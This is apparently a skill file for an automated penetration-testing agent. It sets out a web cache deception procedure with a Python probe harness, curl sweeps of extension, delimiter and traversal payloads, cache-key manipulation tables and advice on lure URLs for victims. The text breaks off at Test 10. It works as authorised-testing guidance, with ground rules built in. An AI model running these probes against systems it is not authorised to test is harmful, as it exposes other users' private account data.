---
name: web-cache-deception
category: vulnerabilities
aliases: ["web-cache-deception"]
description: Executable web cache deception procedure - cache fingerprinting, authenticated sink inventory, extension, delimiter and normalization sweeps, cache-key manipulation, a two-identity cross-user proof, decision tree, false positives, the explicit boundary against cache poisoning and desync cache interplay, chain to impact, evidence bar and platform handoff.
depends_on: [cache-poisoning]
---

# Web Cache Deception

The cache in front of the origin decides "is this response a static object I may store and hand to
the next caller" by one set of rules, and the origin decides "which endpoint does this path reach"
by another. When the two parsers disagree, a URL can look cacheable to the edge and resolve to a
private endpoint at the origin. The victim's authenticated response is then stored under a key you
can fetch.

The class is old (path-extension confusion), and the delimiter and normalization research behind
`vendor-001` widened it: cache key and cache rules are computed by a different URL parser than the
origin's mapper, so one character can end the cacheable path for the cache while the origin sees the
sensitive path. `vendor-009` is the same idea with a path-prefix rule and an encoded traversal.

A cache HIT is not a finding. The finding is cross-user: account A's private body at a URL fetched
without account A's credential, proven with two identities you control. Everything below builds to
Test 9, which is where the claim is allowed to exist.

## Ground rules

- Two identities you control. Victim account A is the cached principal; account B is the control
  that shows a different body for the same URL. Never leave a cache entry holding a real user's data.
- Cache-buster on every exploratory request, and remove it only for the final cross-user proof.
- If a cached entry already contains a real user's data, stop fetching, record the entry and time,
  and report. Do not harvest it, and do not enumerate more keys to "size the impact".
- Purge your test entry after the proof when the program or the CDN gives you a lawful way to purge,
  and say in the report that you purged.
- One variable per request. Every sweep changes the tail or the delimiter, not the session and the
  path together.

## What this skill owns

| Question | Owner |
|---|---|
| Key-versus-routing differential, delimiter class, CDN normalization matrix, cross-user proof | this skill |
| Unkeyed input discovery, cache-key normalization across headers and query, poisoning harm model (attacker-chosen body served to everyone who requests the key) | `cache-poisoning` |
| Cache interplay after a desync: smuggled-request cache seeding, negative caching, blast-radius and safety rules, its cache-interplay reference | `http-desync-and-cache` |
| The framing disagreement that produces a desync | `http-request-smuggling`, `http2-desync` |
| Single-packet synchronization and connection-reuse race windows | `race-conditions` |
| Cache or timing oracles that infer victim state without reading the body | `xs-leaks-client-side` |
| Subdomain takeover used as the delivery host for a cached script | `subdomain-takeover` |
| Driving victim and clean browser sessions and capturing their evidence | `browser-session` |

The boundary in one sentence each:

- `cache-poisoning` changes the body stored under a key; this skill stores a legitimate victim's body
  under a key the attacker can read. Poisoning harms everyone who requests the key; deception harms
  one victim whose private response was stored. Mixing the two is the most common cache rejection.
- `http-desync-and-cache` owns the case where a parser framing disagreement lets you choose which
  bytes are cached (its cache-interplay step, including negative caching and the stop rules). Here
  there is no desync: the URL itself is the differential, one request, no shared connection.
- `cache-poisoning` keeps a short path-confusion table for its own reporting. The differential, the
  delimiter sweep, the normalization matrix and the two-identity proof live here; do not duplicate
  its unkeyed-input work when the effect is a private body rather than an attacker-chosen body.

## Mechanism: the assumption that breaks

| Mechanism | The assumption that breaks | What you can see | First move |
|---|---|---|---|
| Extension-based caching | "A `.css` URL is a static asset" | The edge stores a personalized HTML or JSON body under an extension URL | Append `/x.css` to an authenticated path (Test 3) |
| Path-prefix caching | "Everything under `/static/` is public" | A URL under the prefix resolves to `/account` | Prefix plus traversal (Test 6) |
| Content-Type caching | "The response type decides cacheability" | A JSON or HTML body is cached when the type looks static | Force `Accept: text/css`; watch the cache (Test 8) |
| Origin `Cache-Control` alone | "The origin's header controls the CDN" | `no-store` from origin, `HIT` at the edge | Compare origin headers with edge status (Test 8) |
| Router ignores the tail | "The path segments map to resources" | `/account/profile/ANYTHING` renders the profile | Marker diff across tails (Test 3) |
| Delimiter interpretation | "Cache and origin split the URL the same way" | `;`, `%23`, `%2f`, `%00`, `%0a` route differently than they key | Delimiter sweep (Test 5) |
| Double decoding | "One normalization pass is enough" | `%252f` reaches a different path per layer | Key-manipulation matrix (Test 7) |
| Personalized 404 | "An error page has no user data" | 404 body carries the username, tokens or nav state | Treat 404 as a sink (Tests 2, 8) |
| Blanket `Vary: Cookie` | "Per-cookie keys make deception impossible" | Error pages, JSON and health checks omit `Vary` | Find endpoints without it (Test 8) |
| Session response without `Set-Cookie` | "Session pages are not cacheable" | The origin authenticates by cookie and never sets one on the response | Look for pages the VCL or CDN will store (Test 1) |
| Shared cache trust | "A cache is not part of the security boundary" | The edge serves one user's response to another | Cross-user proof (Test 9) |

## Preconditions

| Precondition | How to confirm |
|---|---|
| A shared cache in front of the origin | `Age`, `X-Cache`, `CF-Cache-Status`, `X-Served-By`, `X-Varnish` on two fetches; HIT plus growing `Age` |
| An authenticated page rendering per-user content | Login with account A; the body holds a unique marker (email, id, token, address) |
| The origin accepts a static-looking URL for that page | The same marker appears when a static tail or prefix is appended |
| Cache-key construction differs from origin routing | The tail is keyed (or not) by the edge while the origin ignores it (Test 5/6/7) |
| A delivery path to a victim | A plausible link for a real victim, or a documented program path; the primitive is proven on your own account first |

## Cache layer fingerprint

| Layer | Headers that identify it | Edge-specific checks |
|---|---|---|
| Cloudflare | `CF-Cache-Status`, `CF-Ray`, `Server: cloudflare` | extension list, Page Rules, Cache Everything, tiered cache |
| Akamai | `X-Akamai-*`, `X-Cache-Key`, `X-Cache` | Property Manager rules; `Pragma: akamai-x-cache-on` debug |
| Fastly | `X-Served-By`, `X-Cache`, `Fastly-Debug-Path`, `Surrogate-Key` | VCL normalization; purge surface |
| CloudFront | `X-Cache: Hit from cloudfront`, `Via: ... CloudFront`, `X-Amz-Cf-Id` | cache behavior path patterns; forwarded cookies |
| Varnish | `X-Varnish` (two ids mean HIT), `X-Cache-Hits`, `Via: 1.1 varnish` | default VCL: no `Set-Cookie`, no `Authorization` |
| Nginx proxy cache | `X-Proxy-Cache`, `X-Cache-Status` | `proxy_cache_key` composition; `//` and `%2F` handling |
| Azure Front Door / API gateway / custom edge | `X-Azure-*`, vendor breadcrumbs | rules are per route; test each route |

Cache rules worth knowing before the first probe:

```
Cloudflare default: cache by extension in
[css, js, jpg, jpeg, gif, png, ico, svg, woff, woff2, ttf, eot, pdf, zip, txt]
Edge TTL: 2h default, overridable by origin Cache-Control or Page Rules

Akamai: rules in Property Manager; test each extension and read X-Cache-Key on the debug request

Varnish: default VCL caches a response with no Set-Cookie and no Authorization header
  Common misconfig: a VCL rewrite strips Set-Cookie -> everything becomes cacheable

CloudFront: cache behavior per path pattern; default forwards cookies OFF -> the key
  ignores the session. With no Cache-Control from the origin, the minimum TTL is 86400s

Fastly: VCL-based; test Fastly-Debug-Path and the Surrogate-Key response header
```

## Sinks and high-value targets

Likely origin sinks:

- Pages where any path under a route returns the same content (`/account/profile/ANYTHING`)
- REST-ish routers that ignore trailing segments (a route for `/profile` plus greedy middleware)
- Pages that render user data into the body: session email, API tokens, CSRF tokens, JWTs
- `/api/*` endpoints that match on prefix and ignore the tail
- Personalized 404 handlers that render the shell with the signed-in user's state
- SPAs whose universal route returns the same HTML shell (useful only if the shell embeds secrets)

High-value targets:

- `/account`, `/account/settings`, `/me`, `/api/v1/me`, `/api/user`
- `/billing`, `/payments`, `/invoices`, `/orders` (card last4, addresses)
- `/api/csrf`, `/api/session`, `/api/bootstrap` returning JSON with tokens
- Admin endpoints (`/admin/*`) reachable only by an admin, fetched through a victim admin
- OAuth token reveal endpoints (`/api/tokens`, `/developer/api-keys`)
- `/share/*`, `/public/*`, `/help/*` style prefixes whose cache rule is broader than the content

## Cache key versus origin routing

The cache decides "static, store it" by one of: a file extension at the end of the path, a prefix
match (`/static/`, `/assets/`, `/_next/static/`, `/public/`), the response `Content-Type`, or the
origin's `Cache-Control`. The origin decides "what to return" by its routing table, middleware that
strips `;params` or fragments, and its 404 or SPA fallback.

The exploitable URL is the one both sides read differently: the cache reads `/account/profile/x.css`
as static and stores it, the origin reads it as `/account/profile` and returns the account. Find the
pair (cache rule, origin route) first; the delimiter only decides whether the pair survives parsing.

## Required probes (completion gate)

A web cache deception row is complete only when every probe below has a verdict with evidence.
Keep the matrix in the run notes; a missing probe is a respawn, not a negative.

| Probe | What it proves |
|---|---|
| `fingerprint` | A shared cache exists and serves this host |
| `sink` | The page renders a marker unique to account A |
| `extension` | A static extension caches the dynamic body |
| `delimiter` | A delimiter differential reaches the dynamic route |
| `normalization` | A dot-segment or encoding reaches the route under a cache prefix |
| `key-manipulation` | The variant changes the cache key while the origin still resolves |
| `clean-fetch` | The same URL without cookies returns account A's body |
| `cross-user` | Two identities produce different bodies at the same URL |
| `ttl` | The entry lifetime is measured |
| `purge` | The test entry was removed or a purge path exists |

## Decision tree

```
GET /account/x.css as account A
|-- second request (no cookie) is MISS/DYNAMIC and body has no marker
|   |-- Age present but body generic -> you warmed a non-personal object; pick another sink
|   +-- no cache headers at all -> host is not cached; try a static-like host or another route
|-- second request is HIT and body carries account A's marker
|   |-- account B's marker differs at the same URL -> CONFIRMED cross-user (Test 9)
|   |-- account B receives the same body -> public body; no deception
|   +-- only your own browser shows it -> browser cache, not the shared cache
|-- marker appears but no HIT
|   |-- Cache-Control: private or Vary: Cookie honored end to end -> not cacheable here
|   +-- HIT on a path with query/cookies only -> key includes them; try a key without them
|-- .css rejected (404, redirect, login)
|   |-- sweep delimiters (; %3b %23 %00 %0a %09 %2f %252f \ ..%2f ..;/)
|   |-- sweep cache prefixes (/static/ /assets/ /_next/ /public/)
|   +-- sweep extensions (.map .json .txt .xml .svg .woff2 .avif ...)
|-- the origin 404 page is personalized
|   +-- treat 404 as the sink; the same extension and delimiter sweep applies
|-- a cacheable JSON or API response
|   +-- cache-rule question, not key-vs-routing; check whether an unkeyed input lets you choose
|       the body -> hand to cache-poisoning
+-- a desync or smuggling effect appears while testing the cache
    +-- stop and hand to http-desync-and-cache; its safety rules govern
```

## Probe harness

Two credential jars, one request function. Stdlib only, so it runs in the image.

```bash
cat > /tmp/wcd_probe.py <<'PY'
import hashlib, os, time, urllib.error, urllib.request

BASE = os.environ.get("OBS_BASE", "https://target.example")
UA = "Mozilla/5.0 (compatible; obsidra-probe/1)"

def req(url, cookie=None, headers=None, method="GET", timeout=20.0):
    """One request. cookie=None sends no cookie, which is the clean-fetch control."""
    # No Cache-Control header by default: a client no-cache/no-store can force the edge to
    # bypass or revalidate, which would turn every probe into a MISS.
    h = {"User-Agent": UA, "Accept": "*/*"}
    if cookie:
        h["Cookie"] = cookie
    h.update(headers or {})
    r = urllib.request.Request(url, headers=h, method=method)
    t0 = time.monotonic()
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp:
            raw, code, hdrs = resp.read(), resp.status, resp.headers
    except urllib.error.HTTPError as e:
        raw, code, hdrs = e.read(), e.code, e.headers
    except Exception as e:
        return {"status": 0, "len": 0, "sha": "", "err": repr(e), "raw": b"",
                "age": None, "cache": None, "cc": None, "vary": None, "ctype": None,
                "ms": int((time.monotonic() - t0) * 1000)}
    low = {k.lower(): v for k, v in hdrs.items()}
    cache = (low.get("cf-cache-status") or low.get("x-cache")
             or low.get("x-proxy-cache") or low.get("x-cache-status"))
    return {"status": code, "len": len(raw),
            "sha": hashlib.sha256(raw).hexdigest()[:16], "err": "",
            "age": low.get("age"), "cache": cache, "cc": low.get("cache-control"),
            "vary": low.get("vary"), "ctype": low.get("content-type"),
            "ms": int((time.monotonic() - t0) * 1000), "raw": raw}

def fmt(d):
    return "status=%s len=%s age=%s cache=%s cc=%s vary=%s" % (
        d["status"], d["len"], d["age"], d["cache"], d["cc"], d["vary"])

def marker(d, needle):
    return needle.encode() in d["raw"]

def sweep(urls, cookie=None, needle=None):
    """One line per URL; prints whether the marker and a cache header are present."""
    for u in urls:
        d = req(u, cookie=cookie)
        hit = marker(d, needle) if needle else None
        print("%-72s %s marker=%s" % (u, fmt(d), hit))
        time.sleep(0.2)
PY
```

The `marker=` column is the only column that decides the finding; cache headers decide whether the
body can be delivered to someone else.

## Test 1: Fingerprint the cache

Two fetches of a static asset: the second must show a hit class and a non-zero or growing `Age`.
If the host has no cache, every later test is wasted.

```bash
T=https://target.example
ASSET=/static/app.css
for i in 1 2; do
  curl -sS -o /dev/null -D /tmp/wcd_fp.$i \
    -w "req$i status=%{http_code} len=%{size_download} ttfb=%{time_starttransfer}\n" \
    "$T$ASSET?cb=wcd$i"
  grep -iE '^(age|x-cache|cf-cache-status|x-served-by|x-varnish|x-proxy-cache|via|cache-control|vary):' /tmp/wcd_fp.$i
  sleep 1
done
```

```python
import time
exec(open("/tmp/wcd_probe.py").read())
a = req(BASE + "/static/app.css?cb=wcd1")
time.sleep(1)
b = req(BASE + "/static/app.css?cb=wcd1")
print("first ", fmt(a))
print("second", fmt(b))
print("hit class:", b["cache"])
```

Interpretation:

- Second fetch `HIT` and `Age` non-zero -> shared cache confirmed on this host.
- `Age: 0` on every request but a stable `ETag` -> the edge revalidates; extension caching may still
  store, check the dynamic path before giving up.
- Different POPs answer differently; the hit class can flip between two fetches. Note the header set
  rather than a single value.

## Test 2: Inventory authenticated sinks and principal markers

Log in as account A and account B, keep both cookie jars, and record one marker per account and per
page. The marker is the whole finding; pick fields that change between the two accounts.

```bash
T=https://target.example
A=/tmp/wcd_a.jar
B=/tmp/wcd_b.jar
# platform: obsidra_test_account(action="plan", host="target.example")
# platform: obsidra_test_account(action="register", host="target.example", max_accounts=2)
# platform: obsidra_test_account(action="reveal", id="<id>", reveal=true)
curl -sS -c "$A" -o /dev/null -w "A login=%{http_code}\n" -X POST "$T/api/auth/login" \
  -H 'Content-Type: application/json' \
  -d '{"email":"account-a@example.test","password":"REPLACE_A"}'
curl -sS -c "$B" -o /dev/null -w "B login=%{http_code}\n" -X POST "$T/api/auth/login" \
  -H 'Content-Type: application/json' \
  -d '{"email":"account-b@example.test","password":"REPLACE_B"}'

for P in /account /account/settings /api/me /api/session /api/bootstrap; do
  printf '%-24s ' "$P"
  curl -sS -b "$A" -o /tmp/wcd_a.body -D /tmp/wcd_a.h -w 'status=%{http_code} len=%{size_download} ' "$T$P"
  curl -sS -b "$B" -o /tmp/wcd_b.body -w 'B len=%{size_download}\n' "$T$P"
  grep -oiE '[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+' /tmp/wcd_a.body | head -1
done
```

```python
exec(open("/tmp/wcd_probe.py").read())
cookie_a = open("/tmp/wcd_a.cookie").read().strip() if os.path.exists("/tmp/wcd_a.cookie") else ""
# or copy the session cookie value from the jar:
# cookie_a = "session=REPLACE"
for path in ("/account", "/account/settings", "/api/me", "/api/session"):
    d = req(BASE + path, cookie=cookie_a)
    print("%-22s %s" % (path, fmt(d)))
    print("   body head:", d["raw"][:160])
```

Record per page: the account A marker, the account B value of the same field, the response code for
a clean request without cookies, and whether the response sets `Cache-Control` or `Vary`. Pages that
differ by account and return `200` without cookies are the best sinks.

## Test 3: Extension sweep

Append a static tail to each authenticated path and keep the marker check. The extension list is the
cheap half of the class; run all of it before moving to delimiters.

```bash
T=https://target.example
JAR=/tmp/wcd_a.jar
for P in /account /account/settings /api/me /api/session; do
  for E in css js png jpg jpeg gif ico svg woff woff2 ttf eot pdf zip txt xml json map webmanifest wasm avif webp mp4; do
    U="$T$P/x.$E?cb=wcd$RANDOM"
    CODE=$(curl -sS -b "$JAR" -o /tmp/wcd_ext.body -D /tmp/wcd_ext.h \
      -w '%{http_code}' "$U")
    MARK=$(grep -c '@' /tmp/wcd_ext.body || true)
    CACHE=$(grep -iE '^(cf-cache-status|x-cache|x-proxy-cache):' /tmp/wcd_ext.h | tr -d '\r' | head -1)
    printf '%-40s %-22s status=%s at=%s %s\n' "$P/x.$E" "$(basename "$P")" "$CODE" "$MARK" "$CACHE"
  done
done
```

```python
exec(open("/tmp/wcd_probe.py").read())
cookie_a = "session=REPLACE_A"     # value from /tmp/wcd_a.jar
EXTS = ("css js png jpg jpeg gif ico svg woff woff2 ttf eot pdf zip txt xml json "
        "map webmanifest wasm avif webp mp4").split()
needle = "account-a@example.test"  # the account A marker from Test 2
for path in ("/account", "/account/settings", "/api/me"):
    for ext in EXTS:
        u = BASE + path + "/x." + ext
        d = req(u, cookie=cookie_a)
        if marker(d, needle):
            print("MARKER", u, fmt(d))
```

Verdict rules:

- The marker appears in the extension URL body -> the origin ignored the tail. Go to Test 4 and
  confirm the edge stores it.
- `404` with a personalized shell -> the 404 handler is the sink; keep the same extension list.
- `302` to login -> that URL shape is not authenticated: check the captured request's `Cookie`
  header (the tail may have hit a route with its own session check) before concluding the cookie path
  is wrong; cookie path matching is prefix-based, so a longer path still carries the cookie.
- `200` but no marker -> the route resolved to a different page (a static handler, an error page, or
  the SPA shell). Check whether the shell embeds user JSON.

## Test 4: Cache read-back and clean-session proof

Cacheability is proven by the edge, not by the origin. Fetch the candidate URL as account A, then
fetch the identical URL with no cookie inside a window where the entry should still exist.

```bash
T=https://target.example
JAR=/tmp/wcd_a.jar
CAND="/account/settings/x.css"
# 1. warm as account A (remove any prior buster for this request)
curl -sS -b "$JAR" -o /tmp/wcd_warm.body -D /tmp/wcd_warm.h "$T$CAND"
grep -iE '^(cf-cache-status|x-cache|age|cache-control|vary|content-type):' /tmp/wcd_warm.h
grep -c '@' /tmp/wcd_warm.body
# 2. read back with no credential
curl -sS -o /tmp/wcd_read.body -D /tmp/wcd_read.h "$T$CAND"
grep -iE '^(cf-cache-status|x-cache|age|cache-control|vary|content-type):' /tmp/wcd_read.h
grep -c '@' /tmp/wcd_read.body
# 3. exactly one request, no revalidate header
curl -sS -o /tmp/wcd_read2.body -D /tmp/wcd_read2.h "$T$CAND"
cmp -s /tmp/wcd_read.body /tmp/wcd_read2.body && echo "identical across two clean reads"
```

```python
exec(open("/tmp/wcd_probe.py").read())
cookie_a = "session=REPLACE_A"
needle = "account-a@example.test"
url = BASE + "/account/settings/x.css"
warm = req(url, cookie=cookie_a)
clean = req(url)
print("warm ", fmt(warm), "marker:", marker(warm, needle))
print("clean", fmt(clean), "marker:", marker(clean, needle))
```

Controls that stop the common false positive:

- The clean fetch must be the only request between warm and read; a dashboard or a health check that
  hits the same URL can rotate the entry.
- Use a different client (different `User-Agent`, different egress if possible). A HIT from your own
  browser cache is not the shared cache; `Age` and the edge header distinguish them.
- A negative control with a cache buster (`?cb=control`) proves the buster is keyed: it must MISS and
  carry no marker while the unbusted URL HITs. If the buster does not change the key, your MISS and
  HIT controls are not isolating entries: use a different buster (a path segment rather than a query
  value) or accept that all callers share one entry and adjust the collision logic in Test 9.

## Test 5: Delimiter sweep

When `.css` alone fails, sweep delimiters between the route and the extension. Each row is a
different parser pair; run them all in one pass and keep the pass/fail table.

| Tail | Example URL | What the origin does | What the cache sees |
|---|---|---|---|
| Semicolon matrix | `/account/profile;.css` | Tomcat and Spring strip `;.css`, route `/account/profile` | `.css` at the end, store as static |
| Semicolon path param | `/account/profile;x=1/x.css` | Java stacks strip `;x=1`, route the profile | Path ends in `.css` |
| Encoded semicolon | `/account/profile%3b.css` | Some stacks decode and strip; others treat as literal | Decoder-dependent |
| Encoded fragment | `/account/profile%23.css` | Origin may strip the `%23` tail as a fragment | Literal `%23`, sees `.css` |
| Null byte | `/account/profile%00.css` | Origin truncates at null | Sees the full string with `.css` |
| Newline or CR | `/account/profile%0a.css`, `%0d.css`, `%09.css` | Some CDNs pass raw control bytes through; the origin normalizes | Normalizer-dependent |
| Double slash | `/account//profile/x.css` | Origin normalizes `//` to `/` | May key the literal `//` |
| Encoded slash | `/account%2fprofile/x.css` | Origin decodes to a path segment | Cache keys the encoded form |
| Double-encoded slash | `/account%252fprofile/x.css` | Two decode passes reach `/` | Cache decodes once |
| Backslash | `/account\settings.css` | IIS treats `\` as `/` | Cache treats it as a literal |
| Dot-segment | `/account/../account/x.css` | Origin resolves `..` | Cache may not resolve before keying |
| Traversal with semicolon | `/account/..;/account/x.css` | Tomcat treats `..;` as a path parameter | Cache normalizes or not |
| Query as extension | `/account/profile?x.css` | Origin ignores the query for routing | Some caches do not key the query |
| Space before extension | `/account/profile%20.css` | Origin trims or 404s | Cache sees a `.css` tail |

```python
exec(open("/tmp/wcd_probe.py").read())
cookie_a = "session=REPLACE_A"
needle = "account-a@example.test"
base_paths = ("/account", "/account/profile", "/account/settings", "/api/me")
tails = ("/x.css", ";.css", ";x=1/x.css", "%3b.css", "%23.css", "%00.css", "%0a.css",
         "%0d.css", "%09.css", "//x.css", "%2fprofile/x.css", "%252fprofile/x.css",
         "\\settings.css", "/../account/x.css", "/..;/account/x.css", "?x.css")
for path in base_paths:
    for tail in tails:
        u = BASE + path + tail
        d = req(u, cookie=cookie_a)
        if marker(d, needle):
            hit = "HIT" if (d["cache"] or "").lower().find("hit") >= 0 else "miss?"
            print("MARKER %-46s cache=%s age=%s" % (u, hit, d["age"]))
```

Then rerun the passing rows as a clean fetch (Test 4) because a delimiter can route correctly while
the cache refuses to store: only the pair matters.

## Test 6: Normalization and static-prefix traversal

Path-prefix rules are the second big source: anything under `/static/`, `/assets/`, `/_next/` or
`/public/` is cacheable, and a traversal or an encoded dot-segment resolves to the private route.

Send traversal bytes raw: `curl` removes literal dot segments unless `--path-as-is` is set, so a
test of `/static/../account` without the flag proves nothing. Encoded dot segments (`%2e%2e`) and an
encoded slash (`%2f`) need no flag because they are not path segments to the client.

```bash
T=https://target.example
JAR=/tmp/wcd_a.jar
for U in \
  "/static/..%2f..%2faccount/settings" \
  "/static/%2e%2e/account/settings" \
  "/assets/..;/account/settings" \
  "/_next/static/..%2f..%2faccount" \
  "/public/..%252f..%252faccount/settings" \
  "/static/..%2faccount%2fsettings"   "/static/../account/settings" ; do
  printf '%-52s ' "$U"
  curl -sS --path-as-is -b "$JAR" -o /tmp/wcd_trav.body -D /tmp/wcd_trav.h \
    -w 'status=%{http_code} len=%{size_download} ' "$T$U"
  CACHE=$(grep -iE '^(cf-cache-status|x-cache|x-proxy-cache):' /tmp/wcd_trav.h | tr -d '\r' | head -1)
  printf 'marker=%s %s\n' "$(grep -c '@' /tmp/wcd_trav.body || true)" "$CACHE"
done
```

```python
exec(open("/tmp/wcd_probe.py").read())
cookie_a = "session=REPLACE_A"
needle = "account-a@example.test"
variants = [
    "/static/..%2f..%2faccount/settings",
    "/static/%2e%2e/account/settings",
    "/assets/..;/account/settings",
    "/_next/static/..%2f..%2faccount",
    "/public/..%252f..%252faccount/settings",
    "/static/..%2faccount%2fsettings",
    "/static/../account/settings",
]
for v in variants:
    d = req(BASE + v, cookie=cookie_a)
    print("%-52s %s marker=%s" % (v, fmt(d), marker(d, needle)))
```

The pair to look for: the origin resolves `/static/..%2f..%2faccount/settings` to the account page
(the marker appears) and the edge keys the leading `/static/` (a static rule applies). If the edge
rejects the traversal with a `400`, the CDN normalized before the rule; a different encoding or a
different prefix is the next attempt.

## Test 7: Cache-key manipulation

Each row changes what the cache believes the key is while the origin keeps resolving the private
route. Use a unique buster only on the key experiments, and remove it for Test 9.

The reverse direction is the delivery primitive: when the cache keys a query value the origin
ignores for routing (`?v=1`, `?utm_source=x.css`), you can mint a unique key per victim that still
renders that victim's private page. That avoids collisions between victims in one shared entry and
is the reason a per-victim link works. A cache that strips the query before keying collapses every
victim into one entry, which is noisier but still a cross-user read.

| Technique | What changes | Effect | Example |
|---|---|---|---|
| Extension append | A static extension follows a dynamic path | The edge sees static, the origin ignores the tail | `/account/profile/x.css` |
| Double-encoded slash | `%252F` decodes to `%2F` then `/` across layers | The cache keys the encoded form, the origin resolves a slash | `/account%252Fprofile%252Fx.css` |
| Semicolon delimiter | The origin treats `;` as a parameter separator | The origin strips `;.css`, the cache keys the full string | `/account/profile;.css` |
| Encoded fragment | `%23` before the extension | The origin may strip the fragment, the cache sees a literal | `/account/profile%23.css` |
| Static-prefix traversal | A cached prefix plus a dot-segment | The cache keys the prefix, the origin resolves the target | `/static/..%2f..%2faccount/settings` |
| Query as extension | `?x.css` or `?utm_source=x.css` suffix | Some caches key the query, the origin ignores it for routing; a keyed query mints one entry per victim | `/account/profile?x.css` |
| Matrix parameter | `;x=1` before the extension | Java stacks strip matrix params, the cache preserves them | `/account/profile;x=1/x.css` |
| Backslash confusion | `\` as a path separator | IIS treats `\` as `/`, the cache treats it as literal | `/account\settings.css` |
| Null byte | `%00` before the extension | The origin truncates at null, the cache sees the full path | `/account/settings%00.css` |
| Control character | `%0a` or `%0d` in the path | Some CDNs pass it through, the origin normalizes | `/account/profile%0a/x.css` |

```python
exec(open("/tmp/wcd_probe.py").read())
cookie_a = "session=REPLACE_A"
needle = "account-a@example.test"
variants = [
    "/account/profile/x.css",
    "/account%252Fprofile%252Fx.css",
    "/account/profile;.css",
    "/account/profile%23.css",
    "/static/..%2f..%2faccount/settings",
    "/account/profile?x.css",
    "/account/profile;x=1/x.css",
    "/account\\settings.css",
    "/account/settings%00.css",
    "/account/profile%0a/x.css",
]
for v in variants:
    warm = req(BASE + v, cookie=cookie_a)
    clean = req(BASE + v)
    print("%-44s warm_marker=%-5s clean_marker=%-5s clean_cache=%s clean_age=%s" % (
        v, marker(warm, needle), marker(clean, needle), clean["cache"], clean["age"]))
```

A row is a candidate only when the clean fetch returns the marker. Then confirm with the
clean-session controls in Test 4 and the two identities in Test 9.

## Test 8: Response-header trust and header-driven caching

The origin's headers are advisory to the edge. Test whether the edge obeys them, and whether a
controlling header is even stored with the body.

```bash
T=https://target.example
JAR=/tmp/wcd_a.jar
U="$T/account/settings/x.css?cb=wcdheader"
# origin intent versus edge behavior
curl -sS -b "$JAR" -o /dev/null -D /tmp/wcd_h1 "$U"
grep -iE '^(cache-control|pragma|expires|vary|age|cf-cache-status|x-cache|set-cookie):' /tmp/wcd_h1
sleep 1
curl -sS -o /dev/null -D /tmp/wcd_h2 "$U"
grep -iE '^(cache-control|vary|age|cf-cache-status|x-cache):' /tmp/wcd_h2

# content-type-driven caching: ask for a static type
curl -sS -b "$JAR" -o /tmp/wcd_css.body -D /tmp/wcd_css.h \
  -H 'Accept: text/css,*/*;q=0.1' "$T/account/settings?cb=wcdcss"
grep -iE '^(content-type|cache-control|vary|cf-cache-status|x-cache):' /tmp/wcd_css.h
```

```python
exec(open("/tmp/wcd_probe.py").read())
cookie_a = "session=REPLACE_A"
for accept in ("*/*", "text/css,*/*;q=0.1", "application/json"):
    d = req(BASE + "/account/settings?cb=wcdaccept", cookie=cookie_a,
            headers={"Accept": accept})
    print("%-26s ctype=%-24s %s" % (accept, d["ctype"], fmt(d)))
```

Header questions to answer, in this order:

1. Does the origin send `Cache-Control: private` or `no-store`, and does the edge still store the
   response? A `HIT` with `Age` on a `no-store` response is the differential; an edge page rule or a
   `Surrogate-Control` header that overrides the origin is the usual reason.
2. Does the origin send nothing at all? Then the edge default decides, usually by extension, which is
   why the extension sweep matters.
3. Does a personalized 404 page omit `Cache-Control` while the dynamic page sends it? The 404 is then
   the easier sink: it renders the shell with the user's data and carries no cache directive.
4. Is a controlling header excluded from the stored copy? A cache can store a body while excluding a
   selected header (the selective-header exclusion mechanism in `vendor-028`), so an origin header
   that would have blocked the read does not protect the cached object.
5. Is the response `Set-Cookie` bearing? Default VCL refuses to cache it; a rewrite that strips
   `Set-Cookie` before `beresp` makes everything cacheable, which is the Varnish pattern to test.
6. Does `Vary` list `Cookie`? Then per-cookie keys exist and cross-user delivery is unlikely on that
   path; find endpoints where `Vary` is missing or only `Accept-Encoding`.

## Test 9: Two-identity cross-user proof

This is the finding. Account A is the victim; account B and a cookieless client are the controls.
Fetch account A's deception URL in a real browser session (that is what a victim does), then read
the same URL without account A's credential and compare bodies.

```bash
T=https://target.example
DELIVERY="/account/settings/tax-form-2026.pdf"   # the URL the victim opens
# 1. victim side, in the platform browser with account A logged in
# platform: browser_session(action="navigate", lease_id="<victim lease>", url="https://target.example/delivery")
# 2. attacker side, no cookie, no browser cache
curl -sS -o /tmp/wcd_att.body -D /tmp/wcd_att.h "$T$DELIVERY"
grep -iE '^(cf-cache-status|x-cache|age|cache-control|vary|content-type):' /tmp/wcd_att.h
grep -oiE '[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+' /tmp/wcd_att.body | head -3
# 3. control: account B's own fetch of the same URL must show a different marker
curl -sS -b /tmp/wcd_b.jar -o /tmp/wcd_b.body "$T$DELIVERY"
grep -oiE '[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+' /tmp/wcd_b.body | head -3
```

```python
exec(open("/tmp/wcd_probe.py").read())
a_marker = "account-a@example.test"
b_marker = "account-b@example.test"
url = BASE + "/account/settings/tax-form-2026.pdf"
clean = req(url)
print("attacker read", fmt(clean), "A marker:", marker(clean, a_marker),
      "B marker:", marker(clean, b_marker))
d = req(url)
print("repeat       ", fmt(d), "A marker:", marker(d, a_marker))
```

Steps, in order:

1. `obsidra_test_account` plan then register two identities for the host; reveal the credentials.
2. Log account A into a `browser_session` profile and navigate to the delivery URL. This is the
   request that stores the private body.
3. From the command line with no cookie, fetch the same URL and check the marker. The clean client
   must not send `Cache-Control: no-cache` or `no-store` (either can make the edge bypass or
   revalidate) and must not have a browser cache; plain `curl` and the harness send neither, so the
   warm entry is served.
4. `browser_session` with a second, clean profile as the control: it must render the login page or
   the anonymous shell unless the cache serves the victim body (the same result the CLI read shows).
5. Confirm the body is account A's, not public: compare with account B's value and with the
   cookieless value from before the warm request.
6. Capture two artifacts: `browser_session` `action="screenshot"` of the rendered victim page as
   account A, and the raw header pair from the clean read as the delivery evidence. A screenshot
   alone does not show the cache header, and a header alone does not show whose body it was.
7. Keep the delivery URL semantics plausible: a tax form, an invoice, a shared document. This is the
   lure argument, not a technical step.

Delivery and impact:

- One deception URL per victim, because the stored body is the victim's. Mass impact scales with how
  many victims visit their own URL inside the TTL, so a lure that looks per-user (a document link)
  works better than a shared one.
- A URL that contains the victim's own identifier is plausible and gives you the marker to look for;
  do not put someone else's identifier in a URL you send to a real person.

## Test 10: TTL, region and re-poisoning

Measure the entry lifetime before claiming how an attacker maintains a fresh copy, and note that
CDN POPs are independent.

```bash
T=https://target.example
U="/account/settings/x.css?cb=wcdttl"
